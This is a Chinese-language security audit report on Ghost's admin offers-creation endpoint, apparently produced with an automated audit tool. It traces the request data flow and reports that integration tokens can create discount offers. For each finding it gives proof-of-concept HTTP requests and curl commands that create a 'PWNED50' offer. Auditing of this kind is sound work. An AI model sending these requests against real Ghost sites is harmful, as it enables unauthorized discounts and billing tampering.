# 接口审计报告

## 1. 审计入口
- 审计函数：`api.offers.add`
- 路由/URL：`POST /ghost/api/admin/offers`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):127
  - [offers.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/offers.js):63
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `offers[0].name` | JSON body | string | 是 | offer 唯一名 |
| 请求体 | `offers[0].code` | JSON body | string | 是 | 优惠码 |
| 请求体 | `offers[0].display_title` | JSON body | string | 是 | 展示文案 |
| 请求体 | `offers[0].display_description` | JSON body | string | 是 | 展示文案 |
| 请求体 | 其它 offer 字段 | JSON body | mixed | 是 | 可能含 tier/cadence/type/status/coupon 关联 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 可用 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):127 注册：`router.post('/offers', mw.authAdminApi, http(api.offers.add));`
2. `tokenPermissionCheck` 对 `offers POST` 放行 integration token。
3. endpoint 在 [offers.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/offers.js):63：
   - 直接读取 `frame.data.offers[0]`
   - 调用 `offersService.api.createOffer(frame.data.offers[0], frame.options)`
4. `OffersAPI.createOffer()` 在 [offers-api.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/offers/application/offers-api.js):57：
   - 开启事务
   - 构造 `UniqueChecker`
   - 调用 `Offer.create(data, uniqueChecker)`
   - repository `save(offer, saveOptions)`
5. 这说明该接口不是简单 metadata 写入，而是新的优惠资产创建入口，会进入 Offer 域模型与持久化层。

## 4. 漏洞列表

### 漏洞 1: integration token 可创建新的优惠活动
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `POST /offers` 直接创建新的促销对象，但当前仍被 integration token allowlist 放行。攻击者一旦获得集成 token，就可以创建新的折扣活动、污染营销配置，甚至为后续支付链路滥用铺路。
- 漏洞触发数据流：
  `POST /ghost/api/admin/offers`
  -> `tokenPermissionCheck` 放行 `offers POST`
  -> `api.offers.add`
  -> `offersService.api.createOffer`
  -> `Offer.create(data, uniqueChecker)`
  -> repository `save`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/offers HTTP/1.1
Host: target
Authorization: Ghost INTEGRATION_TOKEN
Content-Type: application/json

{
  "offers": [{
    "name": "rogue-offer",
    "code": "PWNED50",
    "display_title": "Injected offer"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/offers' \
  --data '{"offers":[{"name":"rogue-offer","code":"PWNED50","display_title":"Injected offer"}]}'
```
- 影响：
  可污染优惠体系、制造意外折扣活动，并为后续付费流程攻击建立新入口。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  域模型和 `UniqueChecker` 会做部分唯一性约束。
- 绕过/失败原因分析：
  唯一性检查无法替代权限隔离。

### 漏洞 2: offer 创建进入完整域模型，潜在影响面覆盖 coupon/tier/cadence 关系
- 结论：可能存在
- 漏洞等级：中高
- 漏洞原理：
  `createOffer()` 将请求体直接送入 `Offer.create()` 域构造流程。若调用方可控制 tier、cadence、type、status、coupon 等字段，则一次请求就可能创建与真实计费资产绑定的优惠对象，而不仅是“营销文案”。
- 漏洞触发数据流：
  `frame.data.offers[0]`
  -> `offersService.api.createOffer(data)`
  -> `Offer.create(data, uniqueChecker)`
  -> repository `save`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/offers HTTP/1.1
Host: target
Authorization: Ghost TOKEN
Content-Type: application/json

{
  "offers": [{
    "name": "rogue-offer",
    "code": "PWNED50",
    "status": "active"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Authorization: Ghost TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/offers' \
  --data '{"offers":[{"name":"rogue-offer","code":"PWNED50","status":"active"}]}'
```
- 影响：
  若验证成立，攻击者可直接操纵优惠与计费策略。
- 利用前提：
  需要了解该域模型实际接受的字段范围。
- 现有防护：
  域模型本身可能拒绝非法组合。
- 绕过/失败原因分析：
  是否完全可利用取决于 `Offer.create()` 的字段约束，但写权限本身已经过宽。

## 5. 待验证点
- `Offer.create()` 实际接受的完整字段集合。
- 新建 offer 是否会同步影响公开支付页面或 Portal。

## 6. 结论
这是一个高影响营销/计费配置写接口。已确认 integration token 可以触达创建路径，剩余重点在于域模型允许的字段范围。
